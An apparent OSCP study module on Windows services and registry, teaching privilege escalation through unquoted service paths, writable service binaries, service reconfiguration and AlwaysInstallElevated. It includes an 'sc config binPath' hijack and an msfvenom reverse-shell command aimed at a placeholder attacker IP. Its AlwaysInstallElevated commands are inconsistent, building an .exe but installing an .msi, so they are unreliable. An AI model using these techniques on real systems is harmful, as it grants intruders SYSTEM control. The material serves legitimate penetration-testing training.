# Windows Services & Registry

> **Difficulty:** Intermediate  
> **Prerequisites:** [01 - Windows Operating System Fundamentals](01-windows-fundamentals.md)  
> **Estimated Study Time:** 2.5 hours  
> **OSCP Relevance:** Critical (Misconfigured services and registry keys represent the core of Windows host privilege escalation)

---

## Learning Objectives
- [ ] Understand the architecture of the Service Control Manager (SCM) and Windows Services.
- [ ] Master the Windows Registry structure (HKEY_LOCAL_MACHINE, HKEY_CURRENT_USER).
- [ ] Identify and exploit Unquoted Service Paths.
- [ ] Audit weak service binary permissions and weak service configuration permissions.
- [ ] Inspect Scheduled Tasks for user-writable execution scripts.

---

## 1. What Is It?
Windows Services are long-running executable applications that run in the background without user interaction, managed centrally by the Service Control Manager (SCM). Most services execute under high-privilege accounts such as `NT AUTHORITY\SYSTEM`. The Windows Registry is a hierarchical database that stores configuration settings for the operating system, hardware, services, and software.

## 2. Why Does It Matter?
Services and scheduled tasks are the primary workhorses of Windows systems. When a service is configured with insecure file permissions, unquoted paths, or weak registry entries, an unprivileged user can hijack the execution path. When the service starts, the hijacked code executes with the service's privileges—typically `SYSTEM`.

## 3. How Does It Work?
### The Service Control Manager (SCM)
```text
User / Administrator ──> SCM (services.exe) ──> Starts Service Binary (under SYSTEM context)
```
Each service has a registry key under:
`HKLM\SYSTEM\CurrentControlSet\Services\<ServiceName>`
containing:
- `ImagePath`: The full command line and binary path executed by SCM.
- `ObjectName`: The user account under which the service executes (`LocalSystem`, `LocalService`, etc.).
- `Start`: Startup type (Automatic, Manual, Disabled).

## 4. Technical Deep Dive
### Candidate 1: Unquoted Service Paths
When a service path contains spaces and lacks enclosing quotation marks:
`C:\Program Files\My Software\Custom Service\service.exe`
Windows searches for binaries in the following order:
1. `C:\Program.exe`
2. `C:\Program Files\My.exe`
3. `C:\Program Files\My Software\Custom.exe`
4. `C:\Program Files\My Software\Custom Service\service.exe`

If a standard user has write permission to `C:\Program Files\My Software\`, they can place a malicious payload named `Custom.exe`. When the service restarts, Windows executes `Custom.exe` as `SYSTEM`.

### Candidate 2: Weak Service Binary Permissions
If a low-privileged user has write (`M` or `F`) permissions to the service binary itself:
```cmd
icacls "C:\Program Files\VulnerableApp\service.exe"
```
The user can replace `service.exe` with a reverse shell binary and restart the service (`sc stop <name>` then `sc start <name>` or trigger a reboot).

### Candidate 3: Weak Service Configuration (`ChangeConfig`)
If a user has permission to modify the service configuration:
```cmd
sc config VulnerableService binPath= "C:\Users\Public\shell.exe"
sc stop VulnerableService
sc start VulnerableService
```

### Candidate 4: AlwaysInstallElevated Policy
If the following two registry keys are both set to `1` (DWORD):
- `HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer\AlwaysInstallElevated`
- `HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer\AlwaysInstallElevated`
Any user can execute an `.msi` Windows Installer package with elevated `SYSTEM` privileges:
```cmd
msfvenom -p windows/x64/shell_reverse_tcp LHOST=[ATTACKER_IP] LPORT=[ATTACKER_PORT] -f exe-service -o [SERVICE_BINARY_NAME].exe
msiexec /quiet /qn /i setup.msi
```

## 5. Enumeration Perspective
Query services using `wmic`, `sc`, or PowerShell:
```cmd
:: Find unquoted service paths
wmic service get name,displayname,pathname,startmode | findstr /i "Auto" | findstr /i /v "C:\Windows\" | findstr /i /v '"""'

:: Check file permissions with icacls
icacls "C:\Program Files\App\service.exe"

:: Check AlwaysInstallElevated registry
reg query HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
reg query HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated
```

## 6. Attack Perspective
When an unquoted path or weak binary is discovered:
1. Verify write permissions in the intermediate directory using `icacls`.
2. Craft a reverse shell payload using `msfvenom`.
3. Drop the binary at the hijacked path.
4. Restart the service or reboot the target.

## 7. Defensive Perspective
Enclose all service paths in quotation marks. Restrict write permissions on `C:\Program Files` subdirectories to Administrators. Audit service configuration rights with `AccessChk`. Never enable `AlwaysInstallElevated`.

## 8. Real-World Example
In a standard OSCP machine, a third-party backup service had an unquoted path: `C:\Program Files (x86)\Backup Tool\Engine\backup.exe`. The directory `C:\Program Files (x86)\Backup Tool` had write permissions granted to `BUILTIN\Users`. Dropping `Engine.exe` into that folder and restarting the host yielded a `SYSTEM` shell on reboot.

## 9. Practical Lab Exercise
- **Objective**: Identify an unquoted service path and test write permissions.
- **Procedure**:
  1. Enumerate services:
     ```cmd
     wmic service get name,pathname | findstr /v "C:\Windows\"
     ```
  2. Inspect permissions on candidate folder:
     ```cmd
     icacls "C:\Program Files\TargetApp"
     ```
  3. Confirm if `(W)` or `(F)` is granted to `Users` or `Authenticated Users`.

## 10. Common Mistakes
- Finding an unquoted service path but failing to check if you have write access to any intermediate directory.
- Forgetting to check if you have permission to restart the service (`sc stop`/`sc start`).

## 11. Related Concepts
- [Windows Users, Groups & Tokens](02-users-groups.md)
- [Windows Privilege Escalation Techniques](06-windows-privesc.md)
- [Windows Privilege Escalation Playbook](../07-privesc/03-windows-privesc.md)

## 12. OSCP Relevance
### Why does an OSCP student need this?
Unquoted service paths and weak service permissions are standard Windows privilege escalation vectors in the exam.
### Where does it appear during enumeration?
Service and registry enumeration scripts (WinPEAS).
### How could it become part of an attack path?
Hijacking a service path to achieve local `SYSTEM` execution.
### Which later OSCP topic depends on it?
Windows privilege escalation and automated script analysis.

## 13. Key Takeaways
- Unquoted service paths + spaces + write permission = PrivEsc.
- `AlwaysInstallElevated` requires both HKLM and HKCU set to 1.
- Use `icacls` to verify write permissions before deploying payloads.

## 14. Knowledge Check
1. Why does `C:\Program Files\My Service\app.exe` present a potential unquoted service path vulnerability?
2. What registry keys must both be set to 1 for `AlwaysInstallElevated` to be exploitable?

## Sources
- Microsoft Docs: Service Control Manager.
- Microsoft Docs: icacls command-line reference.
